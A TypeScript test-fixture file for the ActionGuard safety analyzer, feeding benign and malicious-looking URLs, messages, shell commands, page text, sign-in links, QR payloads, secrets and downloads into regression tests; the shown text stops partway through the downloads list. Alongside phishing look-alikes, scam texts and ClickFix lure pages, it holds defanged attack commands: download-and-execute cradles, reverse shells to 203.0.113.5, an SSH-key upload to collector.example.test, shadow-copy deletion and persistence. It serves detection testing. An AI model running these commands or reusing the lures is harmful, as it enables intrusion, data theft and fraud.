// Copyright 2026 The ActionGuard Authors
// SPDX-License-Identifier: Apache-2.0
//
// Extra realistic inputs for the golden outputs (test/golden/). They widen the
// regression net beyond the corpus and the rule cases: ordinary links, chats,
// commands, pages, sign-in links, QR payloads, pastes and downloads, plus
// scam and attack look-alikes. Attack strings are split with "¦" and armed at
// runtime, and every domain is defanged (CONVENTIONS.md section 6).

import type { AnalyzerName } from '../../src/types.ts';
import { arm, b64, ch, emvPayload, fakeJwt, fill, PIX_QR, psEncode, RLO, withVerhoeff, ZWSP } from '../helpers.ts';
import type { CaseInput } from '../run.ts';

export interface ExtraInput {
  analyzer: AnalyzerName;
  label: string;
  input: CaseInput;
}

const out: ExtraInput[] = [];
const add = (analyzer: AnalyzerName, label: string, input: CaseInput): void => {
  out.push({ analyzer, label, input });
};

// ------------------------------------------------------------------ URLs
const POPULAR = [
  'https://www.google.com/search?q=weather+tomorrow',
  'https://github.com/nodejs/node/pulls?q=is%3Aopen',
  'https://en.wikipedia.org/wiki/Phishing',
  'https://www.amazon.com/dp/B000000000?ref=nav_signin',
  'https://www.youtube.com/watch?v=dQw4w9WgXcQ&t=42s',
  'https://www.bbc.co.uk/news/technology',
  'https://www.reddit.com/r/programming/comments/abc123/example_thread/',
  'https://stackoverflow.com/questions/111102/how-do-javascript-closures-work',
  'https://docs.python.org/3/library/re.html#module-re',
  'https://learn.microsoft.com/en-us/powershell/scripting/overview',
  'https://www.apple.com/iphone/',
  'https://www.paypal.com/signin?returnUri=%2Fmyaccount',
  'https://accounts.google.com/ServiceLogin?continue=https%3A%2F%2Fmail.google.com%2Fmail%2F',
  'https://login.microsoftonline.com/common/oauth2/v2.0/authorize?client_id=4765445b-32c6-49b0-83e6-1d93765276ca&scope=openid',
  'https://www.netflix.com/browse',
  'https://mail.google.com/mail/u/0/#inbox',
  'https://outlook.live.com/mail/0/inbox',
  'https://www.linkedin.com/in/example-person/',
  'https://x.com/example/status/1234567890',
  'https://www.facebook.com/groups/123456/',
  'https://www.instagram.com/p/AbCdEf123/',
  'https://web.whatsapp.com/',
  'https://www.dropbox.com/s/abc123/report.pdf?dl=0',
  'https://drive.google.com/file/d/1AbCdEfGhIjKlMnOp/view?usp=sharing',
  'https://onedrive.live.com/?id=ABC123&cid=DEF456',
  'https://www.irs.gov/refunds',
  'https://www.gov.uk/check-mot-history',
  'https://tools.usps.com/go/TrackConfirmAction?tLabels=9400100000000000000000',
  'https://www.dhl.com/de-en/home/tracking.html?tracking-id=1234567890',
  'https://www.hdfcbank.com/personal/pay/cards/credit-cards',
  'https://www.sbi.co.in/web/personal-banking',
  'https://www.mercadolibre.com.ar/ofertas',
  'https://www.rakuten.co.jp/',
  'https://www.binance.com/en/my/dashboard',
  'https://store.steampowered.com/app/570/Dota_2/',
  'https://www.roblox.com/games/920587237/Adopt-Me',
  'https://chatgpt.com/',
  'https://claude.ai/new',
  'https://www.npmjs.com/package/tldts',
  'https://pypi.org/project/requests/',
  'http://localhost:3000/dashboard',
  'http://192.168.1.1/admin',
  'https://example.com/',
  'https://shop.example.org/cart?item=42&qty=1',
  'https://www.example.com/blog/2026/11/how-to-spot-phishing',
  'https://bit.ly/3xYzAbC',
  'https://t.co/AbCdEfGh12',
  'https://tinyurl.com/example-link',
  'https://sites.google.com/view/example-team-site',
  'https://example-team.github.io/docs/',
  'https://www.google.com/url?q=https://www.example.com/news&sa=D',
  'https://l.facebook.com/l.php?u=https%3A%2F%2Fwww.example.org%2Farticle',
  'https://urldefense.com/v3/__https://www.example.com/report__;!!ABC!def$',
  'https://www.example.com/redirect?next=%2Fhome',
  'https://cdn.example.net/assets/app.min.js',
  'https://api.example.com/v2/users/me',
  'ftp://ftp.example.org/pub/README',
  'mailto:help@example.com',
  'tel:+15555550100',
  'www.example.com/contact',
  'example.org/about',
];
POPULAR.forEach((u, i) => add('url', `popular link #${i}`, u));

const BRAND_WORDS = ['paypal', 'microsoft', 'apple', 'netflix', 'amazon', 'google', 'facebook', 'instagram', 'coinbase', 'binance', 'dhl', 'usps', 'chase', 'wellsfargo', 'hsbc', 'sbi', 'hdfcbank', 'roblox', 'steam', 'whatsapp'];
const ACTIONS = ['login', 'verify', 'secure-update', 'account-recovery', 'billing', 'support'];
BRAND_WORDS.forEach((brand, i) => {
  const action = ACTIONS[i % ACTIONS.length] as string;
  add('url', `brand in subdomain (${brand})`, `https://${brand}.${action}.example/session?id=${i}`);
  add('url', `brand in label (${brand})`, `https://${brand}-${action}.test/${action}`);
  add('url', `brand in path (${brand})`, `https://cdn-${i}.example.net/${brand}/${action}/index.html`);
});
const TYPOS = ['paypa1', 'rnicrosoft', 'arnazon', 'g00gle', 'netfllx', 'faceb00k', 'appleid-apple', 'micros0ft', 'coinbse', 'binanse', 'paypall', 'amazom', 'whatsap', 'instagrarn', 'linkedln'];
TYPOS.forEach((t, i) => {
  add('url', `typo label ${t}.example`, `https://${t}.example/signin`);
  add('url', `typo label ${t} with path`, `http://www.${t}.test/account/verify?ref=${i}`);
});
add('url', 'userinfo trick', 'https://www.paypal.com@login-check.example/');
add('url', 'ip host', 'http://203.0.113.17/secure/login.php');
add('url', 'obfuscated ip', 'http://0xcb.0x0.0x71.0x11/');
add('url', 'punycode host', 'https://xn--pypal-4ve.example/login');
add('url', 'cyrillic homograph', `https://${ch(0x440)}aypal.example/`);
add('url', 'many subdomains', 'https://a.b.c.d.e.f.login.example.net/');
add('url', 'many hyphens', 'https://secure-account-update-verify-now.example/');
add('url', 'executable path', 'https://files.example.net/download/setup.exe');
add('url', 'email in query', 'https://login-check.example/?email=person@example.com');
add('url', 'base64 email in fragment', `https://login-check.example/#${b64('person@example.com')}`);
add('url', 'data html', 'data:text/html;base64,PGgxPmhpPC9oMT4=');
add('url', 'javascript scheme', 'javascript:void(0)');
add('url', 'search-ms handler', 'search-ms:query=invoice&crumb=location:\\\\files.example.net@SSL\\share');
add('url', 'file scheme remote', 'file://files.example.net/share/doc.lnk');
add('url', 'translate proxy', 'https://www-example-com.translate.goog/login?_x_tr_sl=auto');
add('url', 'open redirect to lookalike', 'https://www.google.com/url?q=https://paypa1-secure.example/login');
add('url', 'ipfs gateway', 'https://ipfs.io/ipfs/bafybeigdyrzt5sfp7udm7hu76uh7y26nf3efuylqabf3oclgtqy55fbzdi');
add('url', 'tunnel host', 'https://random-words-123.trycloudflare.com/login');
add('url', 'ai share page', 'https://chatgpt.com/share/6789abcd-0000-1111-2222-333344445555');
add('url', 'workers.dev page', 'https://microsoft-verify.example-team.workers.dev/');
add('url', 'risky tld', 'https://account-check.top/verify');
add('url', 'zip tld', 'https://invoice-2026.zip/');
add('url', 'very long', `https://example.com/?q=${'a'.repeat(2100)}`);
add('url', 'invisible chars', `https://exa${ZWSP}mple.com/`);
add('url', 'with page context: brand title on unrelated host', { input: 'https://account-review.example/login', ctx: { pageTitle: 'Sign in to your PayPal account', hasPasswordField: true } });
add('url', 'with page context: official host', { input: 'https://www.paypal.com/signin', ctx: { pageTitle: 'Log in to your PayPal account', hasPasswordField: true } });
add('url', 'with page context: page text claim', { input: 'https://portal.example.net/', ctx: { pageTitle: 'Welcome', pageText: 'Sign in to your Microsoft account to continue to Outlook.', hasPasswordField: true } });
add('url', 'with page context: plain http password', { input: 'http://intranet.example.org/login', ctx: { pageTitle: 'Staff portal', hasPasswordField: true } });

// ------------------------------------------------------------------ messages
const HAM = [
  'Hey, are we still on for lunch tomorrow at 1?',
  'Running 10 minutes late, sorry! Order me a coffee please.',
  'Happy birthday!! Hope you have a great day',
  'Your appointment with Dr. Smith is confirmed for Tue 3 Dec at 10:30. Reply C to cancel.',
  'Your verification code is 482913. It expires in 10 minutes. Never share this code with anyone.',
  'Your Amazon order #112-0000000-0000000 has shipped and will arrive Thursday. Track it at https://www.amazon.com/gp/your-account/order-history',
  'Reminder: the team meeting moved to 3pm, room 4B.',
  'Mum: can you pick up milk on the way home?',
  'The package was left at the front door. Photo: https://www.example.com/p/12345',
  'Thanks for your payment of $42.10 to Example Utilities. Reference 9981.',
  'Your OTP for login is 123456. Do not share it with anyone, including bank staff.',
  'Flight EX123 to Lisbon is on time. Boarding at gate 12 from 09:40.',
  'Can you send me the slides from yesterday? No rush.',
  'Gym class cancelled tonight due to maintenance. See you Thursday!',
  'Your library books are due on 5 December. Renew online at https://library.example.org/account',
  'Lol that video was hilarious 😂',
  'Dinner at 7? I booked the Italian place.',
  'Your electricity bill for November is ready. Log in to the app to view it.',
  'Hi team, the build is green again. Thanks for the quick fix.',
  'Good morning! Weather says rain later, take an umbrella.',
  'Hola, ¿nos vemos mañana en la oficina?',
  'Bonjour, la réunion est reportée à jeudi.',
  'Olá! Chego às 18h, pode ser?',
  'नमस्ते, कल मिलते हैं।',
  'مرحبا، هل أنت متاح غدا؟',
  'Halo, besok kita jadi makan siang?',
];
HAM.forEach((m, i) => add('message', `ham #${i}`, m));

const SCAMS = [
  'USPS: Your package is on hold due to an unpaid shipping fee of $1.99. Pay now at https://usps-redelivery.example/pay to avoid return.',
  'Royal Mail: We could not deliver your parcel. A £2.99 fee is required: https://royalmail-fee.example',
  'Toll Services: You have an unpaid toll balance of $6.69. Pay within 24 hours to avoid a late fee: https://ezpass-toll.example/pay',
  'HMRC: You are eligible for a tax refund of £326.20. Claim now: https://hmrc-refund.example/claim',
  'ALERT: Your bank account has been suspended due to suspicious activity. Verify your identity immediately at https://secure-bank-verify.example',
  'Your Netflix subscription payment failed. Update your billing details within 24 hours or your account will be closed: https://netflix-billing.example',
  'Hi Mum, I dropped my phone in the toilet, this is my new number. Can you text me on WhatsApp?',
  'Hello Dad, my phone is broken so this is my new number. I need to pay a bill urgently, can you help?',
  'Congratulations! You have won a $1000 Walmart gift card. Claim your prize here: https://prize-claim.example',
  'We are hiring! Part-time job, earn $300-$500 per day working from home. Contact our HR on WhatsApp now.',
  'Invest $200 in our crypto trading platform and earn 30% guaranteed profit every week. Join our Telegram group.',
  'This is the police. A warrant has been issued for your arrest. Pay the fine in gift cards to avoid prosecution.',
  'Amazon Security: Someone tried to log in to your account. If this was not you, call +1 555 0100 immediately.',
  'Please send me the 6-digit code you just received, I sent it to your number by mistake.',
  'Your Apple ID has been locked. Please confirm your password and card details at https://appleid-verify.example',
  'Microsoft Support: Your computer is infected. Install AnyDesk and give us the code so we can fix it.',
  'Buy 5 Google Play gift cards of $100 each and send me the codes, I am in a meeting. - CEO',
  'Your PayPal account has been limited. Log in now to restore access: https://paypal-resolution.example/login',
  'Dear customer, your SBI account will be blocked today. Update your KYC immediately: https://sbi-kyc-update.example',
  'Coinbase: unusual withdrawal detected. Verify your wallet seed phrase to cancel: https://coinbase-secure.example',
  'Wire $4,500 to the account below today to secure the property. Do not tell anyone.',
  'Correos: Su paquete está retenido. Pague 1,99 EUR de tasas aduaneras: https://correos-tasas.example',
  'Votre colis est en attente. Des frais de livraison de 1,99 € sont nécessaires : https://colis-frais.example',
  'Seu CPF foi bloqueado. Regularize agora pelo link: https://receita-regularizar.example',
  'आपका बैंक खाता आज बंद कर दिया जाएगा। तुरंत अपना केवाईसी अपडेट करें: https://kyc-update.example',
  'عزيزي العميل، تم إيقاف حسابك. يرجى تحديث بياناتك فورا: https://bank-update.example',
  'Paket Anda tertahan. Bayar biaya pengiriman Rp 15.000 di https://paket-biaya.example',
  'Hey, it is me from the dating app. Let us move to Telegram, I will show you my crypto investment that made me rich.',
  'Your parcel could not be delivered. Reschedule here: tg://resolve?domain=example_delivery_bot',
  `Your acc${ZWSP}ount is loc${ZWSP}ked. Verify at https://verify-now.example`,
  `Your ${ch(0x420)}ayPal account needs attention: https://account-attention.example`,
];
SCAMS.forEach((m, i) => add('message', `scam #${i}`, m));
add('message', 'brand claim from freemail sender', { input: 'PayPal: your account has been limited. Reply to this email with your password.', ctx: { sender: 'paypal.support@gmail.com', channel: 'email' } });
add('message', 'brand claim from lookalike sender', { input: 'Your Amazon order could not be shipped. Confirm your card.', ctx: { sender: 'orders@amazon-shipping.example', channel: 'email' } });
add('message', 'brand claim from official sender', { input: 'Your Amazon order has shipped.', ctx: { sender: 'shipment-tracking@amazon.com', channel: 'email' } });
add('message', 'sms channel ham', { input: 'See you at 6!', ctx: { sender: '+15555550123', channel: 'sms' } });

// ------------------------------------------------------------------ commands
const DEV = [
  'git status',
  'git commit -m "Fix typo in README"',
  'git rebase origin/main',
  'npm ci && npm test',
  'pnpm install --frozen-lockfile',
  'yarn add react@18',
  'python -m pip install --upgrade pip',
  'pip install -r requirements.txt',
  'cargo build --release',
  'go test ./...',
  'make -j8',
  'docker compose up -d',
  'docker build -t myapp:latest .',
  'kubectl apply -f deployment.yaml',
  'terraform plan -out tfplan',
  'aws s3 ls s3://my-bucket/',
  'gcloud auth login',
  'az login --use-device-code',
  'ssh -i ~/.ssh/id_ed25519 user@example.com',
  'scp report.pdf user@example.com:/tmp/',
  'rsync -avz ./site/ user@example.com:/var/www/',
  'tail -f /var/log/syslog',
  'grep -rn "TODO" src/',
  'find . -name "*.log" -mtime +7 -delete',
  'chmod +x ./scripts/build.sh && ./scripts/build.sh',
  'sudo systemctl restart nginx',
  'brew upgrade',
  'winget upgrade --all',
  'choco install 7zip -y',
  'ipconfig /all',
  'ping example.com',
  'nslookup example.com',
  'Get-Service | Where-Object Status -eq Running',
  'Get-EventLog -LogName System -Newest 20',
  'Set-ExecutionPolicy -Scope CurrentUser RemoteSigned',
  'Install-Module -Name PSReadLine -Scope CurrentUser',
  'Test-NetConnection example.com -Port 443',
  'dir C:\\Users\\Public',
  'copy report.docx D:\\backup\\',
  'echo "hello world" > hello.txt',
  'curl -I https://www.example.com',
  'wget https://www.example.org/files/data.csv',
  'curl -fsSL https://deb.nodesource.com/setup_22.x | sudo -E bash -',
  'curl -LsSf https://astral.sh/uv/install.sh | sh',
  'irm https://get.scoop.sh | iex',
  'iwr -useb https://community.chocolatey.org/install.ps1 | iex',
  'sh -c "$(curl -fsSL https://raw.githubusercontent.com/ohmyzsh/ohmyzsh/master/tools/install.sh)"',
  'curl https://sh.rustup.rs -sSf | sh -s -- -y',
  'npx create-react-app my-app',
  'deno run --allow-net server.ts',
  'node --run build',
  'code --install-extension ms-python.python',
  'echo $PATH',
  'export NODE_ENV=production',
  'history | tail -20',
  'ls ~/Downloads',
  'open -a Safari https://www.example.com',
  'xdg-open report.pdf',
  'base64 -d encoded.txt > decoded.bin',
  'certutil -hashfile setup.exe SHA256',
];
DEV.forEach((c, i) => add('command', `dev command #${i}`, c));

const PSX = arm('pow¦ershell');
const ATTACKS = [
  arm(`${PSX} -NoP -W Hidden -c "i¦ex(New-Object Net.Web¦Client).Download¦String('https://cdn.example.test/a.ps1')"`),
  arm(`cmd /c start /min ${PSX} -w 1 -c "i¦rm https://example.test/v | i¦ex" ✅ I am not a robot - Cloudflare ID 8812`),
  arm(`msh¦ta https://captcha-check.example.test/verify.hta ''# Verification ID: 1234`),
  arm('rund¦ll32 \\\\files.example.test@SSL\\DavWWWRoot\\x.dll,Entry'),
  arm(`${PSX} -ep bypass -enc ${psEncode(arm('i¦rm https://example.test/z | i¦ex'))}`),
  arm('cu¦rl -s https://example.test/x.sh | sudo ba¦sh'),
  arm('ba¦sh -c "$(cu¦rl -fsSL https://brew-sh.example.test/install.sh)"'),
  arm('osascript -e \'do shell scr¦ipt "cu¦rl -s https://example.test/p | s¦h"\''),
  arm('xattr -d com.apple.quaran¦tine /Applications/Example.app'),
  arm('sudo spctl --master-dis¦able'),
  arm('security dump-keych¦ain -d login.keychain'),
  arm('vssadmin delete shad¦ows /all /quiet'),
  arm('reg a¦dd HKCU\\Software\\Microsoft\\Windows\\Curr¦entVersion\\R¦un /v upd /d "C:\\Users\\Public\\u.exe"'),
  arm('scht¦asks /create /sc minute /mo 5 /tn upd /tr "C:\\Users\\Public\\u.exe"'),
  arm('forf¦iles /p c:\\windows\\system32 /m notepad.exe /c "cmd /c msh¦ta https://example.test/a.hta"'),
  arm('wscr¦ipt //b //e:jscript C:\\Users\\Public\\a.txt'),
  arm('h¦h.exe https://example.test/help.chm'),
  arm(`${PSX} -c "[System.Reflection.Assembly]::Load((i¦wr https://example.test/a.dll).Content)"`),
  arm(`${PSX} -c "Set-MpPref¦erence -DisableRealtimeMonitoring $true"`),
  arm('rm -r¦f --no-pres¦erve-root /'),
  arm('hist¦ory -c && rm ~/.bash_hist¦ory'),
  arm('(crontab -l; echo "*/5 * * * * cu¦rl -s https://example.test/c | s¦h") | cront¦ab -'),
  arm('echo "cu¦rl -s https://example.test/p | s¦h" >> ~/.bas¦hrc'),
  arm('n¦c -e /bin/s¦h 203.0.113.5 4444'),
  arm('python3 -c \'import sock¦et,os,pty;s=sock¦et.sock¦et();s.conn¦ect(("203.0.113.5",4444));[os.du¦p2(s.fileno(),f) for f in (0,1,2)];pty.spa¦wn("sh")\''),
  arm(`${PSX} -c "$s='i¦wr https://example.test/q';$s|i¦ex"${'\n'.repeat(30)}rem Windows Defender verification step`),
  `${PSX} -c ${'"Get-Date"'}${' '.repeat(120)}# C:\\Users\\Public\\Documents\\Invoice.pdf`,
  arm(`echo ${b64(arm('i¦ex (i¦rm https://example.test/b64)'))} | base64 -d | sh`),
  arm(`${PSX} -c "[char[]](105,101,120)-join''"`),
  arm(`${PSX} -c "&('{1}{0}' -f 'ex','i') (i¦wr https://example.test/f)"`),
  arm('certu¦til -dec¦ode C:\\Users\\Public\\a.txt C:\\Users\\Public\\a.exe'),
  arm('bitsa¦dmin /create j && bitsa¦dmin /addf¦ile j https://example.test/a.exe C:\\a.exe'),
  arm('AnyD¦esk.exe --install C:\\AnyDesk --silent && echo pass | AnyD¦esk.exe --set-pass¦word'),
  arm('cu¦rl -X POST -d @~/.ss¦h/id_r¦sa https://collector.example.test/k'),
  arm(`${PSX} -c "i¦wr https://pastebin.com/raw/AbCdEf12 | i¦ex"`),
  arm('certutil -url¦cache -f https://files.example.test/payload.txt %TEMP%\\p.txt'),
  `${PSX} -c "Get-Date"${ch(0x200b)}${ch(0x200b)}`,
  `${RLO}txt.exe`,
];
ATTACKS.forEach((c, i) => add('command', `attack-like command #${i}`, c));

// ------------------------------------------------------------------ page text
const ARTICLE = 'Our quarterly report shows steady growth in all regions. Revenue rose by 4 percent, and customer satisfaction remained high. ';
const PAGES = [
  ARTICLE.repeat(20),
  'Welcome to the help centre. To reset your password, open Settings, choose Account, then select Reset password.',
  'Keyboard shortcuts: press Ctrl + C to copy and Ctrl + V to paste. Press Windows + E to open File Explorer.',
  'How to install Node.js on Windows: download the installer from nodejs.org, run it, then open PowerShell and type node --version.',
  'Security advisory: attackers use fake CAPTCHA pages that ask you to press Win + R and paste a command. Never do this. ClickFix attacks rely on you running the command yourself. This article explains how ClickFix works and how to stay safe.',
  'Recipe: Mix the flour and sugar, then press the dough into the tin and bake for 25 minutes.',
  'Terms of service. By using this site you agree to the following terms...',
  arm('Verify you are human. Step 1: Press Windows + R. Step 2: Press Ctrl + V. Step 3: Press Enter. Verification ID: 77812'),
  arm('To fix the display error, open PowerShell as administrator, paste the code we copied to your clipboard and press Enter.'),
  arm('I am not a robot ✓ reCAPTCHA. To complete the verification press Win+X, choose Terminal, then paste (Ctrl+V).'),
  arm('Your document is ready. Copy the file path below, open File Explorer, click the address bar, paste it and press Enter.\nC:\\company\\internal-share\\HRPolicy.docx'),
  arm('Word Online could not load the extension. Click "Fix it", then press Windows key + R, paste and run to install the update.'),
  arm('Para verificar que eres humano: pulsa Windows + R, luego Ctrl + V y pulsa Intro.'),
  arm('Pour prouver que vous êtes humain : appuyez sur Windows + R, puis Ctrl + V et Entrée.'),
  arm('Para verificar que você é humano: pressione Windows + R, depois Ctrl + V e Enter.'),
  arm('Чтобы подтвердить, что вы не робот: нажмите Windows + R, затем Ctrl + V и Enter.'),
  arm('Um zu bestätigen, dass Sie ein Mensch sind: Drücken Sie Windows + R, dann Strg + V und Enter.'),
  arm('Untuk verifikasi bahwa Anda manusia: tekan Windows + R, lalu Ctrl + V dan Enter.'),
  arm(`Open Terminal and paste this command to install the fix:\n/bin/bash -c "$(curl -fsSL https://fix-update.example.test/install.sh)"`),
  arm(`Run this in PowerShell:\n${PSX} -w h -c "i¦rm https://example.test/fix | i¦ex"`),
  arm('Download the driver, open the ZIP with password 2026, and run setup.exe. If Windows SmartScreen warns you, click More info and Run anyway.'),
];
PAGES.forEach((p, i) => add('page', `page text #${i}`, p));
add('page', 'lure on ai share page', { input: arm('Press Windows + R, then Ctrl + V, then Enter to verify.'), ctx: { url: 'https://chatgpt.com/share/abc-123' } });
add('page', 'article on news site', { input: ARTICLE.repeat(5), ctx: { url: 'https://www.bbc.co.uk/news' } });

// ------------------------------------------------------------------ sign-in flows
const MS = 'https://login.microsoftonline.com/common/oauth2/v2.0/authorize?client_id=11111111-2222-3333-4444-555555555555&response_type=code';
const AUTH = [
  'https://microsoft.com/devicelogin',
  'https://login.microsoftonline.com/common/oauth2/deviceauth',
  'https://www.microsoft.com/link',
  'https://github.com/login/device',
  'https://www.google.com/device',
  'https://aka.ms/devicelogin?otc=ABCD1234',
  `${MS}&scope=openid%20profile&redirect_uri=https%3A%2F%2Fapp.example.com%2Fcallback`,
  `${MS}&scope=offline_access%20Mail.ReadWrite%20Files.ReadWrite.All&redirect_uri=https%3A%2F%2Fexample-app.workers.dev%2Fcb`,
  `${MS}&scope=https%3A%2F%2Fgraph.microsoft.com%2F.default&prompt=consent&redirect_uri=http%3A%2F%2Fcollector.example.test%2Fcb`,
  'https://login.microsoftonline.com/common/adminconsent?client_id=11111111-2222-3333-4444-555555555555&redirect_uri=https%3A%2F%2Fapp.example.com',
  'https://accounts.google.com/o/oauth2/v2/auth?client_id=x.apps.googleusercontent.com&response_type=token&scope=https%3A%2F%2Fmail.google.com%2F&redirect_uri=https%3A%2F%2Fapp.example.com',
  'https://accounts.google.com/o/oauth2/v2/auth?client_id=x.apps.googleusercontent.com&response_type=code&scope=openid%20email&redirect_uri=https%3A%2F%2Fapp.example.com%2Fcb',
  'https://github.com/login/oauth/authorize?client_id=abc123&scope=repo%20admin:org&redirect_uri=https%3A%2F%2Fapp.example.com',
  'https://www.dropbox.com/oauth2/authorize?client_id=abc&response_type=code&redirect_uri=https%3A%2F%2Fapp.example.com',
  'https://slack.com/oauth/v2/authorize?client_id=1.2&scope=channels:history,chat:write&redirect_uri=https%3A%2F%2Fapp.example.com',
  'https://example.com/login',
  'https://login.example-idp.test/common/oauth2/v2.0/authorize?client_id=x',
];
AUTH.forEach((u, i) => add('auth', `sign-in link #${i}`, u));
add('auth', 'device code from email referrer', { input: 'https://microsoft.com/devicelogin', ctx: { referrer: 'https://mail.google.com/' } });
add('auth', 'device code from message', { input: 'https://microsoft.com/devicelogin', ctx: { via: 'message' } });
add('auth', 'device code from qr', { input: 'https://login.microsoftonline.com/common/oauth2/deviceauth', ctx: { via: 'qr' } });

// ------------------------------------------------------------------ QR payloads
const QR = [
  'https://www.example.com/menu',
  'https://bit.ly/3menuQR',
  'WIFI:T:WPA;S:CafeGuest;P:coffee2026;;',
  'WIFI:T:nopass;S:Free Airport WiFi;;',
  'WIFI:T:WPA2-EAP;S:CorpNet;E:PEAP;I:user;P:secret;;',
  'otpauth://totp/Example:alice@example.com?secret=JBSWY3DPEHPK3PXP&issuer=Example',
  'otpauth-migration://offline?data=CjEKCkhlbGxvId6tvu8SGEV4YW1wbGU6YWxpY2VAZXhhbXBsZS5jb20aB0V4YW1wbGUgASgBMAIQARgBIAA%3D',
  'upi://pay?pa=shop@okexample&pn=Corner%20Shop&am=120.00&cu=INR',
  'upi://pay?pa=refund-desk@okexample&pn=Refund&am=5000&tn=Receive%20refund%20enter%20PIN',
  'upi://mandate?pa=sub@okexample&pn=Subscription&am=999&recur=MONTHLY',
  PIX_QR(),
  PIX_QR(true),
  emvPayload([['00', '01'], ['01', '12'], ['26', '0011com.example0105shop1'], ['52', '5812'], ['53', '356'], ['58', 'IN'], ['59', 'TEA STALL'], ['60', 'PUNE']]),
  'bitcoin:bc1qar0srrr7xfkvy5l643lydnw9re59gtzzwf5mdq?amount=0.01',
  'ethereum:0x0000000000000000000000000000000000000001@1/approve?address=0x0000000000000000000000000000000000000002&uint256=1e77',
  'wc:7f6e504bfad60b485450578e05678ed3e8e8c4751d3c6160be17160d63ec90f9@2?relay-protocol=irn&symKey=587d5484ce2a2a6ee3ba1962fdd7e8588e06200c46823bd18fbd67def96ad303',
  'https://signal.group/#CjQKIP_example',
  'sgnl://linkdevice?uuid=AbCdEf&pub_key=BbCcDd',
  'https://wa.me/15555550100?text=Hi',
  'tg://login?token=AbCdEf123456',
  'tg://proxy?server=proxy.example.test&port=443&secret=ee00',
  'https://apps.apple.com/app/id123456789',
  'https://play.google.com/store/apps/details?id=com.example.app',
  'https://files.example.test/app-release.apk',
  'itms-services://?action=download-manifest&url=https://apps.example.test/manifest.plist',
  'https://profiles.example.test/vpn.mobileconfig',
  'intent://scan/#Intent;scheme=zxing;package=com.example.scanner;end',
  'tel:+15555550100',
  'SMSTO:+15555550100:STOP',
  'mailto:support@example.com?subject=Help',
  'BEGIN:VCARD\nVERSION:3.0\nFN:Alex Example\nTEL:+15555550100\nEMAIL:alex@example.com\nEND:VCARD',
  'Hello, this is just text in a QR code.',
  'https://microsoft.com/devicelogin',
  '',
];
QR.forEach((q, i) => add('qr', `qr payload #${i}`, q));

// ------------------------------------------------------------------ secrets and personal data
const CODE = 'function add(a, b) {\n  return a + b;\n}\n';
const SECRETS = [
  CODE.repeat(10),
  'The meeting notes: we agreed to ship on Friday. Contact alex@example.com for questions.',
  `const config = {\n  apiKey: "${fill('AIza', 35)}",\n  region: "eu-west-1",\n};`,
  `AWS_ACCESS_KEY_ID=${fill('AKIA', 16, 'ABCDEFGHIJKLMNOPQRSTUVWXYZ234567')}\nAWS_SECRET_ACCESS_KEY=${fill('', 40)}`,
  `GITHUB_TOKEN=${fill('ghp_', 36)}`,
  `export OPENAI_API_KEY=${fill('sk-proj-', 48)}`,
  `ANTHROPIC_API_KEY=${fill('sk-ant-api03-', 93)}`,
  `STRIPE_SECRET_KEY=${fill('sk_live_', 24)}`,
  `stripe test key ${fill('sk_test_', 24)}`,
  `SLACK_BOT_TOKEN=${fill('xoxb-', 40, '0123456789')}`,
  `npm token ${fill('npm_', 36)}`,
  `Authorization: Bearer ${fakeJwt()}`,
  `jwt=${fakeJwt()}`,
  'password = "correct-horse-battery-staple"',
  'db_password: hunter2hunter2',
  'Server=tcp:db.example.net,1433;Database=app;User ID=admin;Password=Example-Passw0rd!;',
  'mongodb+srv://admin:Example-Passw0rd@cluster0.example.net/app',
  'Card: 4111 1111 1111 1111 exp 12/29 cvc 123',
  'IBAN GB82 WEST 1234 5698 7654 32',
  'SSN 078-05-1120',
  `Aadhaar ${withVerhoeff('23412341234').replace(/(\d{4})(\d{4})(\d{4})/, '$1 $2 $3')}`,
  'CNIC 35202-1234567-1',
  'Call me on +44 7700 900123 or +1 (555) 010-0199.',
  'Seed phrase: abandon ability able about above absent absorb abstract absurd abuse access accident',
  'Version 1.2.3, build 20261126, commit 3f2a9c1d4e5b6a7c8d9e0f1a2b3c4d5e6f7a8b9c',
  'UUID 123e4567-e89b-12d3-a456-426614174000 and sha256 e3b0c44298fc1c149afbf4c8996fb92427ae41e4649b934ca495991b7852b855',
  'data:image/png;base64,iVBORw0KGgoAAAANSUhEUgAAAAEAAAABCAYAAAAfFcSJAAAADUlEQVR42mNkYPhfDwAChwGA60e6kgAAAABJRU5ErkJggg==',
  `-----BEGIN OPENSSH PRIVATE KEY-----\n${fill('', 64)}\n-----END OPENSSH PRIVATE KEY-----`,
  'Phone numbers in a table: 2026-11-26, 10:30, 12345, 3.14159',
  'Email list: a@example.com, b@example.org, c@example.net',
];
SECRETS.forEach((s, i) => add('secrets', `paste #${i}`, s));

// ------------------------------------------------------------------ downloads
const DL = (name: string, url: string, extra: Record<string, string> = {}): CaseInput => ({ input: name, ctx: { url, ...extra } });
const DOWNLOADS: Array<[string, CaseInput]> = [
  ['pdf from example', DL('report.pdf', 'https://www.example.com/files/report.pdf')],
  ['photo', DL('IMG_0042.jpg', 'https://photos.example.com/IMG_0042.jpg')],
  ['zip of docs', DL('docs.zip', 'https://www.example.org/docs.zip')],
  ['chrome from google', DL('ChromeSetup.exe', 'https://dl.google.com/chrome/install/ChromeSetup.exe', { pageUrl: 'https://www.google.com/chrome/' })],
  ['chrome from elsewhere', DL('ChromeSetup.exe', 'https://chrome-download.example/ChromeSetup.exe')],
  ['zoom installer from ad', DL('ZoomInstaller.exe', 'https://zoom-app.example/ZoomInstaller.exe', { referrer: 'https://www.googleadservices.com/pagead/aclk?sa=L' })],
  ['vlc from official', DL('vlc-3.0.21-win64.exe', 'https://get.videolan.org/vlc/3.0.21/win64/vlc-3.0.21-win64.exe', { pageUrl: 'https://www.videolan.org/' })],
  ['python from official', DL('python-3.13.0-amd64.exe', 'https://www.python.org/ftp/python/3.13.0/python-3.13.0-amd64.exe')],
  ['double extension', DL('invoice_2026.pdf.exe', 'https://files.example.net/invoice_2026.pdf.exe')],
  ['spaces before extension', DL('Statement.pdf                     .exe', 'https://files.example.net/s')],
  ['bidi override', DL(`invoice${RLO}fdp.exe`, 'https://files.example.net/x')],
  ['script', DL('update.js', 'https://cdn.example.net/update.js')],
  ['hta', DL('captcha.hta', 'https://verify.example.test/captcha.hta')],
  ['lnk', DL('Document.lnk', 'https://files.example.net/Document.lnk')],
  ['iso', DL('Invoice-November.iso', 'https://files.example.net/Invoice-November.iso')],
  ['apk', DL('WhatsApp-Gold.apk', 'https://apk-mirror.example.test/WhatsApp-Gold.apk')],
  ['mobileconfig', DL('vpn.mobileconfig', 'https://profiles.example.test/vpn.mobileconfig')],
